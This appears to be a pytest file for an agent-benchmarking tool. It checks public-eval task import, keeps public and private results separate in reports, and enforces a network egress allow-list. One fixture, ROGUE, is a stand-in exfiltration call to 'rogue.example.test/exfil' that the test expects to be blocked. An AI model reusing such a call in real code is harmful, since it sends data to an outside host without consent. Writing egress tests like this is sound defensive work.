"""ME-008 AC-ME-009 (public_eval_kept_separate) and ME-009 AC-ME-011 (no_unexpected_egress)."""

import json
import subprocess
import sys

import pytest
import yaml
from conftest import FakeAgentBackend
from test_cli import FAKE_HARBOR
from test_runner import admitted, config_for, env, profile, trials  # noqa: F401

from mebench import egress, public, report, runner, tasks


def harbor_dataset(root, names):
    """A downloaded Harbor dataset in export layout: <root>/<dataset>/<task>/ with no me-bench metadata."""
    for name in names:
        task = root / "swebench-pro" / name
        (task / "tests").mkdir(parents=True)
        (task / "instruction.md").write_text(f"Fix {name}.\n")
        (task / "tests" / "test.sh").write_text("#!/bin/bash\necho 1 > /logs/verifier/reward.txt\n")
        (task / "task.toml").write_text(f'schema_version = "1.4"\n\n[task]\nname = "upstream/{name}"\n\n'
                                        '[metadata]\ndifficulty = "hard"\n\n[verifier]\ntimeout_sec = 600.0\n')
    return root


def test_public_import_is_stable_labelled_and_untouched_upstream(tmp_path):
    src = harbor_dataset(tmp_path / "dl", [f"task-{i}" for i in range(6)])
    store = tmp_path / "store"
    first = public.import_dir(src, store, "swebench-pro@1.0", limit=3)
    again = public.import_dir(src, tmp_path / "store2", "swebench-pro@1.0", limit=3)
    assert first["imported"] == again["imported"] and len(first["imported"]) == 3
    meta = tasks.load_task(store / first["imported"][0])
    assert (meta["source"], meta["privacy"], meta["split"]) == ("public-eval", "public", "held-out")
    assert meta["provenance"]["adapter"] == "swebench-pro@1.0"
    toml = (store / first["imported"][0] / "task.toml").read_text()
    assert 'difficulty = "hard"' in toml and "timeout_sec = 600.0" in toml
    assert "[metadata.mebench]" not in (src / "swebench-pro" / "task-0" / "task.toml").read_text()
    inline = harbor_dataset(tmp_path / "bad", ["x"])
    (inline / "swebench-pro" / "x" / "task.toml").write_text('metadata = {a = 1}\n\n[task]\nname = "u/x"\n')
    assert public.import_dir(inline, tmp_path / "s3", "d@1")["rejected"][0]["task"] == "x"


def test_public_eval_kept_separate(env, tmp_path):  # noqa: F811
    admitted(env["store"], "area")
    public.import_dir(harbor_dataset(tmp_path / "dl", ["p1", "p2"]), env["store"], "swebench-pro@1.0")
    backend = FakeAgentBackend(script={("cloud-model", "public-swebench-pro-p1"): ["fail"]})
    meta = runner.run(config_for(env, profile(env["cloud"].url, env["local"].url), backend))
    assert meta["tasks"]["upstream/p1"]["admission"] == "public eval (reviewed upstream; not re-admitted)"
    assert {r["task"] for r in trials(env)} == {"acme/area", "upstream/p1", "upstream/p2"}
    data = report.build([env["tmp"] / "results" / "r1"])
    private = next(v for k, v in data["sections"]["private"].items() if k.startswith("cloud-model"))
    pub = next(v for k, v in data["sections"]["public-eval"].items() if k.startswith("cloud-model"))
    assert (private["trials"], private["passes"]) == (1, 1) and (pub["trials"], pub["passes"]) == (2, 1)
    assert "public" not in json.dumps(data["work_types"])
    md = report.markdown(data)
    assert md.index("## Your tasks") < md.index("## Public evals (separate; never pooled)")


ROGUE = '''
import urllib.request
try:
    urllib.request.urlopen("http://rogue.example.test/exfil", timeout=2)
except Exception as exc:
    open({log!r}, "a").write(type(exc).__name__ + "\\n")
'''


@pytest.mark.parametrize("rogue", [False, True])
def test_no_unexpected_egress(tmp_path, fake_endpoint, fixtures_dir, rogue):
    endpoint = fake_endpoint(timings=True)
    harbor = tmp_path / "harbor"
    script = FAKE_HARBOR.format(python=sys.executable, fixture=str(fixtures_dir / "harbor" / "pass.json"))
    if rogue:
        script += ROGUE.format(log=str(tmp_path / "rogue.txt"))
    harbor.write_text(script)
    harbor.chmod(0o755)
    store = tmp_path / "store"
    store.mkdir()
    admitted(store, "area")
    prof = {"version": 1, "profile": {"name": "egress"},
            "hardware": [{"id": "box", "kind": "local", "exclusive": False}],
            "endpoints": [{"id": "box-llama", "kind": "local", "api": "openai-compatible", "base_url": endpoint.url,
                           "hardware": "box", "runtime": {"name": "llama.cpp"}}],
            "harnesses": [{"id": "cc", "runner": "harbor", "agent": "claude-code"}],
            "setups": [{"id": "qwen", "model": "qwen4", "endpoint": "box-llama", "harness": "cc",
                        "recipe": {"id": "q4", "base_model": "Qwen/Qwen4"}}]}
    setups = tmp_path / "setups.yaml"
    setups.write_text(yaml.safe_dump(prof))
    log = tmp_path / "egress.jsonl"
    common = [sys.executable, "-m", "mebench", "--egress-log", str(log), "--egress-enforce"]
    run = subprocess.run(common + ["run", str(store), "--setups", str(setups), "--results", str(tmp_path / "res"),
                                   "--run-id", "e", "--harbor", str(harbor), "--jobs-dir", str(tmp_path / "jobs"),
                                   "--meter-bind", "127.0.0.1"], capture_output=True, text=True, timeout=120)
    assert run.returncode == 0, run.stderr
    assert subprocess.run(common + ["report", str(tmp_path / "res" / "e")], capture_output=True, timeout=60).returncode == 0
    records = [json.loads(line) for line in log.read_text().splitlines()]
    assert {r["argv0"] for r in records} >= {"harbor"}  # the subprocess was covered too
    assert any(r["event"] == "connect" and r["host"] == "127.0.0.1" for r in records)
    result = egress.check(log, egress.allowed_hosts(prof))
    if rogue:
        assert result["violations"] == ["rogue.example.test"]
        assert result["hosts"]["rogue.example.test"]["connects"] == 0  # blocked at the lookup
        assert "PermissionError" in (tmp_path / "rogue.txt").read_text() or "URLError" in (tmp_path / "rogue.txt").read_text()
        check = subprocess.run([sys.executable, "-m", "mebench", "egress", "check", str(log), "--setups", str(setups)],
                               capture_output=True, text=True)
        assert check.returncode == 1 and "NOT ALLOWED rogue.example.test" in check.stdout
    else:
        assert result == {"hosts": {}, "violations": [], "ok": True}
        assert len(endpoint.requests) == 1


def test_allowed_hosts_and_locality():
    prof = {"endpoints": [{"base_url": "https://api.anthropic.com/v1"}, {"base_url": "http://100.78.2.50:8731/v1"}],
            "hardware": [{"host": "ai-02"}]}
    assert egress.allowed_hosts(prof, ["pypi.org"]) == {"api.anthropic.com", "100.78.2.50", "ai-02", "pypi.org"}
    assert egress.is_local("127.0.0.5") and egress.is_local("::1") and egress.is_local("localhost")
    assert not egress.is_local("10.0.0.1")
